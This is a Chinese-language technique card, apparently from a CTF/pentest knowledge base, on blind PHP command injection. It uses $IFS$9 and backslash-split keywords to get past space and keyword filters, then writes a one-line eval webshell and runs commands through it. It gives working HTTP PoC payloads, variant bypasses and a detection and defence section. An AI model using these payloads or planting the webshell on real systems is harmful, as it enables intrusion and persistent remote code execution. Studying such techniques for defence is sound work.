---
id: web-php-rce-ifs-backslash-filter-write-webshell
title: 无回显命令注入过滤空格与关键词：$IFS$9 顶空格、ec\ho 与 sell.ph\p 反斜杠拆词，echo 重定向写一句话木马
type: scenario
domain: web
path: web/php/rce
technique: command-injection-ifs-backslash-split-echo-webshell-write
tags:
- php
- rce
- command-injection
- waf-bypass
- ifs
- backslash
- webshell
- no-echo
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1027
  verified_at: '2026-12-10T05:10:14+08:00'
  notes: 已对照原文与图08核对：登录后无回显命令执行，用$IFS$9代空格、反斜杠拆ec\ho与sell.ph\p写入sell.php，随后POST参数123执行system并回显flag，与原文及截图一致；de-dup的$IFS与写马近似卡均related非同链；原文未标注组件版本，未设affected_versions；未复跑PoC
url: /docs/web/php/rce/web-php-rce-ifs-backslash-filter-write-webshell/
draft: false
kb_aliases:
- $IFS$9 绕过空格
- 反斜杠拆关键词 ec\ho
- ph\p 绕过 php 关键词
- 无回显命令执行写马
- echo 一句话写 webshell
---

## 一句话结论

登录后的命令执行点无回显、且过滤了空格与若干关键词时，用 shell 的 `$IFS$9` 顶替空格、用反斜杠把关键词拆开（`ec\ho`、`sell.ph\p`），拼出 `echo '<?=eval($_POST[123])?>'>/var/www/html/sell.ph\p` 写入一句话木马，再访问木马 POST `123=system(...)` 取回稳定回显。

## 原理

- **空格过滤的等价物**：shell 分词由 IFS 决定，`${IFS}` 展开为默认分隔符；`$IFS$9` 中 `$9`（无第 9 个位置参数时为空）让展开结果更不像是「空格变量」，但分词效果等价，原始 payload 中不出现 0x20。
- **关键词过滤的等价物**：反斜杠在未加引号/双引号上下文中只转义下一个字符，shell 在词法阶段删除反斜杠但保留字符本身——`ec\ho` 与 `echo`、`sell.ph\p` 与 `sell.php` 完全等价，而过滤器的字符串匹配只看到 `ec\ho`/`ph\p`。这与单引号内的内容不同：`'<?=eval($_POST[123])?>'` 由 shell 原样传给 echo，反斜杠只用于无引号部分。
- **写入与回显分离**：命令执行无回显时，用 `>` 重定向把 echo 的输出落成 Web 目录下的 PHP 文件；`<?=eval($_POST[123])?>` 是最短的一句话，POST 参数 `123` 直接传入 `eval`。
- **为什么成立**：过滤发生在 shell 解析前，只对原始字符串做匹配；IFS 展开、反斜杠删除都在解析阶段发生，最终交给 `echo`、重定向与文件系统的语义与正常拼写完全一致。

## 触发条件

- 存在命令执行 sink（system/exec/shell_exec/反引号等）且把用户输入直接拼进 shell，无 `escapeshellarg`/白名单。
- 空格被过滤，但 `$`、`{}`、反斜杠、重定向符 `>`、单引号可用；目标 shell 为 bash/兼容 POSIX shell（`${IFS}`、反斜杠、重定向为 POSIX 能力）。
- 关键词黑名单只匹配原始字符串（如 `echo`、`php`），未做引号/反斜杠归一化。
- Web 根目录可写（或存在可写且可访问的目录）。

## 利用步骤

1. 用无空格命令（如 `id`、`sleep$IFS$9 3` 观察时延）确认命令执行与无回显；分别测试含空格、含 `echo`/`php` 的 payload，确定实际黑名单集合。
2. 确认 Web 根路径（源码泄露、报错、`phpinfo` 或常见路径探测）与写权限。
3. 发送写入 payload：`ec\ho$IFS$9'<?=eval($_POST[123])?>'>/var/www/html/sell.ph\p`。
4. 访问 `/sell.php`，POST `123=system('cat /flag.txt');`（可继续换成任意命令或换成编码器木马）。
5. 若 `>` 也被拦，改用 `|tee` 或 base64 管道写马（见关联卡）。

## PoC

```http
POST /  HTTP/1.1
Content-Type: application/x-www-form-urlencoded

command=ec\ho$IFS$9'<?=eval($_POST[123])?>'>/var/www/html/sell.ph\p
```

```http
POST /sell.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

123=system('cat /flag.txt');
```

原文实测写入 `/var/www/html/sell.php` 后通过 POST 参数 `123` 执行命令并取回 flag。

## 变体与关联

- 空格替代：`${IFS}`、`$IFS$1`、`<`/`<>` 重定向、`{cat,file}` 花括号、`$'\x20'`、换行，见 [[web-php-rce-command-injection-space-slash-filter-bypass]]。
- 关键词拆分的其它形式：变量拼接 `a=ec;b=ho`、引号删除 `ec""ho`、位置参数 `ec$1ho`、通配/编码，见 [[web-php-rce-command-name-blacklist-equivalent-rewrites]]；本卡的增量是把反斜杠拆词直接用于「echo+php 后缀」的一句话写马组合。
- 写马通道变体：`>` 被过滤用 `|tee` 见 [[web-php-rce-blacklist-no-slash-no-redirect-tee-write-webshell]]；字符集白名单下用 base64 管道见 [[web-php-rce-command-injection-blacklist-base64-tee-webshell]]。
- 边界：`escapeshellarg`/参数化调用、对反斜杠与引号做归一化后再匹配关键词、Web 目录不可写或禁用 `eval` 时失效。

## 检测与防御

- **修复**：避免 shell 拼接，改用语言内置 API；必须调用外部命令时用 `escapeshellarg`/`escapeshellcmd` 并做参数白名单（如 IP/域名格式）。
- **加固**：Web 目录去除执行权限或用只读挂载；`disable_functions` 限制；上传/写入监控。
- **检测**：请求中出现 `$IFS`、`$9`、反斜杠夹在关键词中间（`ec\ho`、`ph\p`）、`echo` 配 `>` 写 `.php`、一句话特征 `<?=eval($_POST[`；文件系统出现带 eval 的新 PHP 文件与随后对该文件的 POST 访问。
